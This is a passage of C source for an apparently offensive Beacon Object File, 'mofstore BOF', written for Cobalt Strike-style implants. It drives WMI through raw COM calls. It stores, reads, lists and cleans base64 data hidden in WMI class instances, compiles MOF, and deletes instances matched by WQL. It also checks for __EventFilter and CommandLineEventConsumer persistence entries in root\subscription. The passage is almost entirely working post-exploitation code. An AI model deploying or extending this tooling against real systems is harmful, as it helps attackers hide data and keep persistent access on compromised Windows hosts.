        BeaconPrintf(CALLBACK_OUTPUT, "[-] DELETE_WQL_B64: failed to decode base64 WQL.\n");
        return;
    }
    if (wlen > 1400) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] DELETE_WQL_B64: WQL too long (%d > 1400 chars).\n", wlen);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, wql);
        return;
    }

    WmiConn c;
    if (!wmi_connect(ns, &c)) {
        wmi_close(&c);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, wql);
        return;
    }

    void *en = wmi_exec_query(c.svc, wql);
    int deleted = 0, failed = 0;
    if (en) {
        for (int round = 0; round < 1024; round++) {
            void *obj = NULL;
            unsigned long got = 0;
            HRESULT hr = ((IEnumWbemClassObject *)en)->lpVtbl->Next((IEnumWbemClassObject *)en, 3000, 1, (IWbemClassObject **)&obj, &got);
            if (hr != 0 || got == 0 || !obj) break;
            VARIANT v;
            variant_init_empty(&v);
            WCHAR prop[16];
            a_to_w("__PATH", prop, 16);
            if (IWbemClassObject_Get((IWbemClassObject *)obj, prop, 0, &v, NULL, NULL) == 0 && V_VT(&v) == VT_BSTR && V_BSTR(&v)) {
                HRESULT dhr = ((IWbemServices *)c.svc)->lpVtbl->DeleteInstance((IWbemServices *)c.svc, V_BSTR(&v), 0, NULL, NULL);
                if (dhr == 0) deleted++; else failed++;
            } else {
                failed++;
            }
            OLEAUT32$VariantClear(&v);
            ((IUnknown *)obj)->lpVtbl->Release((IUnknown *)obj);
        }
        ((IUnknown *)en)->lpVtbl->Release((IUnknown *)en);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] DELETE_WQL_B64: WQL ExecQuery failed (check syntax and namespace %s).\n", ns);
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] DELETE_WQL_B64 done: deleted %d instance(s), %d failure(s) in %s.\n", deleted, failed, ns);
    wmi_close(&c);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, wql);
}

/* cmd=7: pure C COM check whether an __EventFilter and CommandLineEventConsumer with key `key`
 * exist in root\subscription. Emits: SUBSTATUS\t<key>\t<filter:0|1>\t<consumer:0|1>. */
static int wmi_instance_exists_by_name(void *svc, const char *cls, const char *name) {
    char wql[384];
    wql[0] = 0;
    a_append(wql, sizeof(wql), "SELECT Name FROM ");
    a_append(wql, sizeof(wql), cls);
    a_append(wql, sizeof(wql), " WHERE Name = \"");
    a_append(wql, sizeof(wql), name);
    a_append(wql, sizeof(wql), "\"");
    void *en = wmi_exec_query(svc, wql);
    int exists = 0;
    if (en) {
        void *obj = NULL;
        unsigned long got = 0;
        HRESULT hr = ((IEnumWbemClassObject *)en)->lpVtbl->Next((IEnumWbemClassObject *)en, 2000, 1, (IWbemClassObject **)&obj, &got);
        if (hr == 0 && got > 0 && obj) {
            exists = 1;
            ((IUnknown *)obj)->lpVtbl->Release((IUnknown *)obj);
        }
        ((IUnknown *)en)->lpVtbl->Release((IUnknown *)en);
    }
    return exists;
}

static void do_sub_status(const char *key) {
    WmiConn c;
    if (!wmi_connect("root\\subscription", &c)) { wmi_close(&c); return; }
    int f = wmi_instance_exists_by_name(c.svc, "__EventFilter", key);
    int k = wmi_instance_exists_by_name(c.svc, "CommandLineEventConsumer", key);
    BeaconPrintf(CALLBACK_OUTPUT, "SUBSTATUS\t%s\t%d\t%d\n", key, f, k);
    wmi_close(&c);
}

/* Entry point (CoffeeLdr calls go). All buffers for strings kept modest to avoid chkstk. */
void go(char *args, int alen) {
    datap p;
    BeaconDataParse(&p, args, alen);
    int cmd = BeaconDataLength(&p) >= 4 ? BeaconDataInt(&p) : 0;
    int flags = BeaconDataLength(&p) >= 4 ? BeaconDataInt(&p) : 0;
    int n = 0;
    char *s_ns  = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_cls = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_key = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_b64 = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    char *s_sha = BeaconDataLength(&p) > 0 ? BeaconDataExtract(&p, &n) : NULL;
    unsigned int size_bytes = BeaconDataLength(&p) >= 4 ? (unsigned int)BeaconDataInt(&p) : 0;

    char ns[256], cls[128], key[128], sha[80];
    ns[0] = cls[0] = key[0] = sha[0] = 0;
    if (s_ns)  { int l = s_len(s_ns); if (l > 255) l = 255; m_copy(ns, s_ns, l); ns[l] = 0; }
    if (s_cls) { int l = s_len(s_cls); if (l > 127) l = 127; m_copy(cls, s_cls, l); cls[l] = 0; }
    if (s_key) { int l = s_len(s_key); if (l > 127) l = 127; m_copy(key, s_key, l); key[l] = 0; }
    if (s_sha) { int l = s_len(s_sha); if (l > 79) l = 79; m_copy(sha, s_sha, l); sha[l] = 0; }

    BeaconPrintf(CALLBACK_OUTPUT, "mofstore BOF: cmd=%d ns=%s cls=%s key=%s\n", cmd, ns, cls, key);

    if (cmd >= CMD_STORE && cmd <= CMD_CLEAN && !is_ident(cls)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] Invalid class name '%s' (must be [A-Za-z_][A-Za-z0-9_]*)\n", cls);
        return;
    }
    switch (cmd) {
        case CMD_STORE:
            if (!is_safe_key(key)) { BeaconPrintf(CALLBACK_OUTPUT, "[-] Key has unsafe characters (keep 1..128 printable ASCII, no quotes/backslash).\n"); return; }
            if (!s_b64 || !s_b64[0]) { BeaconPrintf(CALLBACK_OUTPUT, "[-] data_b64 empty.\n"); return; }
            do_store(ns, cls, key, s_b64, sha, size_bytes);
            break;
        case CMD_READ:
            if (!is_safe_key(key)) { BeaconPrintf(CALLBACK_OUTPUT, "[-] Invalid key.\n"); return; }
            do_read(ns, cls, key);
            break;
        case CMD_LIST:
            do_list(ns, cls);
            break;
        case CMD_CLEAN:
            do_clean(ns, cls, key, (flags & F_CLEAN_ALL));
            break;
        case CMD_MOFCOMPILE_B64:
            if (!s_b64 || !s_b64[0]) { BeaconPrintf(CALLBACK_OUTPUT, "[-] MOFCOMPILE_B64: data_b64 empty.\n"); return; }
            do_mofcompile_b64(ns, s_b64);
            break;
        case CMD_DELETE_WQL_B64:
            if (!s_b64 || !s_b64[0]) { BeaconPrintf(CALLBACK_OUTPUT, "[-] DELETE_WQL_B64: data_b64 empty.\n"); return; }
            do_delete_wql_b64(ns, s_b64);
            break;
        case CMD_SUB_STATUS:
            if (!is_safe_key(key)) { BeaconPrintf(CALLBACK_OUTPUT, "[-] SUB_STATUS: invalid key/name.\n"); return; }
            do_sub_status(key);
            break;
        default:
            BeaconPrintf(CALLBACK_OUTPUT, "[-] Unknown cmd %d\n", cmd);
            break;
    }
}
